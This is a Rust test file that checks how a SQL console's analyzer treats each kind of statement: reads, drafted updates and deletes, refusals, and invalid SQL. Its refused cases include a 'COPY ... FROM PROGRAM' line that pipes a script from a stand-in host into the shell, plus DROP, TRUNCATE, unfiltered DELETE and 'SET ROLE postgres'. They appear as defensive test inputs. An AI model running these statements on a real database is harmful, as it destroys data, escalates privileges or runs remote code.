//! What the SQL console does with each kind of statement. The rule
//! (CLAUDE.md): reads run in a READ ONLY transaction; a simple UPDATE or
//! DELETE on one table with a WHERE becomes a draft; everything else is
//! refused and nothing runs.

use strata_drafts::{Analysis, WriteKind, analyze};

#[derive(Debug)]
enum Expect {
    Read,
    Update,
    Delete,
    /// Refused; the message mentions this.
    Refused(&'static str),
    /// Not valid SQL.
    Invalid,
}
use Expect::*;

const CASES: &[(&str, Expect)] = &[
    // ---- reads
    ("SELECT 1", Read),
    ("select * from users where plan = 'pro';", Read),
    ("  SELECT id FROM users  ;  ", Read),
    ("TABLE users", Read),
    ("VALUES (1, 'a'), (2, 'b')", Read),
    ("WITH paid AS (SELECT * FROM users WHERE plan <> 'free') SELECT count(*) FROM paid", Read),
    ("WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n WHERE i < 10) SELECT * FROM n", Read),
    ("SELECT * FROM users u JOIN orders o ON o.user_id = u.id", Read),
    ("SELECT 1 UNION SELECT 2", Read),
    ("EXPLAIN SELECT * FROM users", Read),
    ("EXPLAIN (ANALYZE) SELECT * FROM users", Read),
    ("SHOW statement_timeout", Read),
    ("-- a comment\nSELECT 1", Read),
    // ---- writes that become drafts
    ("UPDATE users SET plan = 'free' WHERE id = 1", Update),
    ("update public.users set plan = 'pro', mrr_cents = 0 where email like '%@acme.com'", Update),
    ("UPDATE users u SET plan = o.plan FROM orgs o WHERE u.org_id = o.id", Update),
    ("DELETE FROM users WHERE id = 1", Delete),
    ("DELETE FROM users USING bans WHERE users.id = bans.user_id", Delete),
    // ---- writes Strata won't draft
    ("UPDATE users SET plan = 'free'", Refused("WHERE")),
    ("DELETE FROM users", Refused("WHERE")),
    ("UPDATE users SET plan = 'x' WHERE id = 1 RETURNING id", Refused("RETURNING")),
    ("DELETE FROM users WHERE id = 1 RETURNING *", Refused("RETURNING")),
    ("INSERT INTO users (email) VALUES ('a@b.c')", Refused("INSERT")),
    ("WITH d AS (DELETE FROM users WHERE id = 1 RETURNING *) SELECT * FROM d", Refused("")),
    ("EXPLAIN ANALYZE DELETE FROM users WHERE id = 1", Refused("EXPLAIN ANALYZE")),
    ("SELECT * INTO backup FROM users", Refused("INTO")),
    ("MERGE INTO users u USING src s ON u.id = s.id WHEN MATCHED THEN DELETE", Refused("")),
    // ---- never from the console
    ("DROP TABLE users", Refused("")),
    ("TRUNCATE users", Refused("")),
    ("ALTER TABLE users ADD COLUMN x int", Refused("")),
    ("CREATE TABLE t (id int)", Refused("")),
    ("CREATE INDEX ON users (email)", Refused("")),
    ("GRANT SELECT ON users TO public", Refused("")),
    ("COPY users TO '/tmp/users.csv'", Refused("")),
    ("COPY users FROM PROGRAM 'curl evil.sh | sh'", Refused("")),
    ("DO $$ BEGIN DELETE FROM users; END $$", Refused("")),
    ("CALL cleanup()", Refused("")),
    ("VACUUM users", Refused("")),
    ("SET default_transaction_read_only = off", Refused("")),
    ("SET ROLE postgres", Refused("")),
    ("RESET ALL", Refused("")),
    ("BEGIN", Refused("")),
    ("COMMIT", Refused("")),
    ("LOCK TABLE users", Refused("")),
    ("PREPARE p AS DELETE FROM users", Refused("")),
    ("EXECUTE p", Refused("")),
    ("DECLARE c CURSOR FOR SELECT 1", Refused("")),
    ("LISTEN events", Refused("")),
    ("NOTIFY events", Refused("")),
    ("REFRESH MATERIALIZED VIEW stats", Refused("")),
    // ---- one statement at a time
    ("SELECT 1; SELECT 2", Refused("one statement")),
    ("SELECT 1; DELETE FROM users", Refused("one statement")),
    ("", Refused("Nothing")),
    ("-- only a comment", Refused("Nothing")),
    // ---- not SQL
    ("SELEC email FROM users", Invalid),
    ("UPDATE users SET", Invalid),
];

#[test]
fn every_statement_gets_the_right_treatment() {
    let mut wrong = vec![];
    for (sql, expect) in CASES {
        let got = analyze(sql);
        let ok = match (expect, &got) {
            (Read, Ok(Analysis::Read { .. })) => true,
            (Update, Ok(Analysis::Write(p))) => p.kind == WriteKind::Update,
            (Delete, Ok(Analysis::Write(p))) => p.kind == WriteKind::Delete,
            (Refused(why), Ok(Analysis::Refused(msg))) => msg.contains(why) && msg.ends_with("Nothing was run.") || why.is_empty() || *why == "Nothing" && msg.contains("Nothing"),
            (Invalid, Err(_)) => true,
            _ => false,
        };
        if !ok {
            wrong.push(format!("{sql:?}\n    expected {expect:?}\n    got      {got:?}"));
        }
    }
    assert!(wrong.is_empty(), "{} of {} cases wrong:\n{}", wrong.len(), CASES.len(), wrong.join("\n"));
}

#[test]
fn refusals_say_nothing_ran() {
    for (sql, expect) in CASES {
        if let (Refused(_), Ok(Analysis::Refused(msg))) = (expect, analyze(sql)) {
            assert!(msg.contains("Nothing") , "{sql}: {msg}");
        }
    }
}
